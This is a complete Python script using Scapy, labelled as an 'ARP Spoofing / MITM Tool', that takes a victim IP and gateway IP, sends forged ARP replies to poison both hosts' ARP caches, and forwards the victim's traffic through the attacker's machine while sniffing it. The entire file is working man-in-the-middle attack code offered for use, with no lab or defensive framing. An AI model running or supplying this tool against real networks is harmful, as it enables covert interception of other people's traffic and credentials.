from scapy.all import *
from scapy.layers.l2 import Ether, ARP
from scapy.layers.inet import IP
import time
import sys
import argparse
import os
import ctypes
import threading
import signal

# Configuration
stop_event = threading.Event()
gateway_mac = None
target_mac = None
my_mac = None

def is_admin():
    """Checks if the script is running with Administrator privileges."""
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def get_mac(ip):
    """
    Returns MAC address of an IP by sending ARP request.
    """
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    
    # Retry logic
    for _ in range(3):
        try:
            answered_list = srp(arp_request_broadcast, timeout=2, verbose=False)[0]
            if answered_list:
                return answered_list[0][1].hwsrc
        except Exception as e:
            print(f"[!] Error in get_mac: {e}")
        time.sleep(1)
    return None

def spoof(target_ip, spoof_ip):
    """
    Sends an ARP spoofing packet to the target IP address.
    Tells target_ip that spoof_ip is at MY MAC address.
    """
    target_mac_addr = get_mac(target_ip)
    if not target_mac_addr:
        return

    # Explicitly construct Ethernet frame to avoid Scapy warnings and ensure unicast
    # op=2 is ARP Reply (is-at)
    packet = Ether(dst=target_mac_addr) / ARP(op=2, pdst=target_ip, hwdst=target_mac_addr, psrc=spoof_ip)
    sendp(packet, verbose=False)

def restore(dest_ip, source_ip):
    """
    Restores the ARP table of the destination IP.
    """
    dest_mac = get_mac(dest_ip)
    source_mac = get_mac(source_ip)
    if dest_mac and source_mac:
        # Send ARP Reply with correct MACs to restore
        packet = Ether(dst=dest_mac) / ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
        sendp(packet, count=4, verbose=False)

def packet_callback(packet):
    """
    Sniffs and forwards packets between Victim and Gateway.
    """
    global gateway_mac, target_mac, my_mac
    
    if IP in packet:
        try:
            # Check direction and forward
            
            # Victim -> Internet (Forward to Gateway)
            if packet[IP].src == args.target and packet[IP].dst != args.gateway:
                if gateway_mac:
                    packet[Ether].src = my_mac
                    packet[Ether].dst = gateway_mac
                    sendp(packet, verbose=False)
                    
            # Internet -> Victim (Forward to Victim)
            elif packet[IP].dst == args.target:
                if target_mac:
                    packet[Ether].src = my_mac
                    packet[Ether].dst = target_mac
                    sendp(packet, verbose=False)
                    
        except Exception as e:
            pass

def start_sniffing(target_ip, gateway_ip):
    # Only sniff packets related to our target
    filter_str = f"ip host {target_ip}"
    sniff(filter=filter_str, prn=packet_callback, store=False, stop_filter=lambda x: stop_event.is_set())

def main(target_ip, gateway_ip, interface=None):
    global gateway_mac, target_mac, my_mac
    
    if interface:
        conf.iface = interface

    if os.name == 'nt' and not is_admin():
        print("WARNING: You are not running as Administrator.")
        print("ARP Spoofing requires Administrator privileges and Npcap.")
        # Proceeding anyway just in case...

    print(f"[*] Resolving MAC addresses...")
    print(f"[*] Using Interface: {conf.iface}")
    
    try:
        my_mac = get_if_hwaddr(conf.iface)
        print(f"[*] My MAC: {my_mac}")
    except Exception as e:
        print(f"[!] Error getting own MAC: {e}")
        return

    target_mac = get_mac(target_ip)
    if not target_mac:
        print(f"[!] Could not find MAC for Target {target_ip}. Exiting.")
        print("[Tip] Ensure the target is awake and on the same network.")
        return
    print(f"[*] Target ({target_ip}) MAC: {target_mac}")

    gateway_mac = get_mac(gateway_ip)
    if not gateway_mac:
        print(f"[!] Could not find MAC for Gateway {gateway_ip}. Exiting.")
        return
    print(f"[*] Gateway ({gateway_ip}) MAC: {gateway_mac}")

    print(f"[*] Starting ARP Spoofing (MITM) on {target_ip} <--> {gateway_ip}")
    print("[*] Enabling Packet Forwarding (Python-based)...")
    print("[*] Press Ctrl+C to stop and restore network.")

    # Start Sniffer/Forwarder in background
    sniffer_thread = threading.Thread(target=start_sniffing, args=(target_ip, gateway_ip))
    sniffer_thread.daemon = True
    sniffer_thread.start()

    try:
        while not stop_event.is_set():
            # Poison Victim: "Gateway is at My MAC"
            spoof(target_ip, gateway_ip)
            # Poison Gateway: "Victim is at My MAC"
            spoof(gateway_ip, target_ip)
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[!] Detected Ctrl+C! Stopping...")
        stop_event.set()
    finally:
        print("[*] Restoring ARP tables...")
        restore(target_ip, gateway_ip)
        restore(gateway_ip, target_ip)
        print("[*] Done.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="ARP Spoofing / MITM Tool")
    parser.add_argument("-t", "--target", required=True, help="Target (Victim) IP")
    parser.add_argument("-g", "--gateway", required=True, help="Gateway (Router) IP")
    parser.add_argument("-i", "--interface", help="Network Interface to use (e.g., 'Wi-Fi')")

    args = parser.parse_args()
    
    main(args.target, args.gateway, args.interface)
